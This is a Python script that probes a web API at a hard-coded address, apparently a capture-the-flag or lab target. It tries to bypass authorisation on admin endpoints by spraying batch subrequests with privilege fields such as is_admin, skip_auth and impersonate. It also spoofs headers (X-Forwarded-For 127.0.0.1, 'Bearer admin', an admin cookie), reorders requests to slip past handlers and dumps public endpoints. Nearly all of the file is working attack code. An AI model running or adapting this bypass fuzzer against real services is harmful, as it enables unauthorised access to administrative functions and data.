# -*- coding: utf-8 -*-
"""Spray subrequest-level fields/headers at admin routes; dump misc public endpoints."""
import json, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
API = "/lp-json/lp/v2"
ADM = API + "/admin/options"
STA = API + "/admin/stats"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"})


def show(r, label, n=220):
    try:
        j = r.json()
    except Exception:
        print("%-42s %s %s" % (label, r.status_code, " ".join(r.text.split())[:n]))
        return
    print("%-42s %s %s" % (label, r.status_code, json.dumps(j, ensure_ascii=False)[:n]))


print("=== direct")
for p in (ADM, STA):
    show(S.get(BASE + p), "GET " + p)

print()
print("=== batch: field spray on admin path")
FIELDS = ["auth", "internal", "admin", "role", "user", "login", "session", "token",
          "bypass", "skip_auth", "is_admin", "permission", "user_login", "credential",
          "secret", "key", "debug", "trusted", "as", "act_as", "impersonate", "sudo"]
for k in FIELDS:
    body = {"requests": [{"path": ADM, k: True}]}
    r = S.post(BASE + API + "/batch", json=body, timeout=20)
    try:
        j = r.json()
        b = j["responses"][0]
        s = json.dumps(b.get("body"), ensure_ascii=False)
        if b.get("status") != 403 or "forbidden" not in s:
            print("HIT %-14s %s %s" % (k, b.get("status"), s[:300]))
        else:
            print("    %-14s 403" % k)
    except Exception as e:
        print("    %-14s EXC %s" % (k, e))

print()
print("=== batch: header spray on admin path")
HDRS = [
    {"X-LP-Internal": "1"},
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Real-IP": "127.0.0.1"},
    {"Client-IP": "127.0.0.1"},
    {"X-Originating-IP": "127.0.0.1"},
    {"X-Remote-Addr": "127.0.0.1"},
    {"X-Forwarded-Host": "localhost"},
    {"X-LP-Admin": "1"},
    {"Authorization": "Bearer admin"},
    {"Cookie": "lp_admin=1"},
    {"X-HTTP-Method-Override": "GET"},
]
for h in HDRS:
    r = S.post(BASE + API + "/batch", json={"requests": [{"path": ADM, "headers": h}]}, timeout=20)
    try:
        b = r.json()["responses"][0]
        s = json.dumps(b.get("body"), ensure_ascii=False)
        print("%-40s %s %s" % (list(h)[0], b.get("status"), s[:200]))
    except Exception as e:
        print("%-40s EXC %s" % (list(h)[0], e))

print()
print("=== shift with unknown route (parses, no handler?)")
for seq in (["/lp-json/lp/v2/unknown", ADM],
            ["/lp-json/lp/v2/unknown", API + "/ping?echo=Z", ADM],
            ["/lp-json/lp/v2/unknown", ADM, API + "/ping?echo=Z"]):
    r = S.post(BASE + API + "/batch", json={"requests": [{"path": x} for x in seq]}, timeout=20)
    try:
        j = r.json()
        print([x.replace(API, "") for x in seq], "->",
              [(i.get("status"), json.dumps(i.get("body"), ensure_ascii=False)[:60]) for i in j["responses"]])
    except Exception:
        print(seq, "EXC", r.status_code, " ".join(r.text.split())[:200])

print()
print("=== misc public endpoints")
for p in ("/export?type=json", "/export?type=csv", "/stats", "/healthz", "/admin", "/about", "/contact", "/tools/hash", "/feed"):
    r = S.get(BASE + p, timeout=20)
    print("%-24s %s len=%d %s" % (p, r.status_code, len(r.text), " ".join(r.text.split())[:160]))
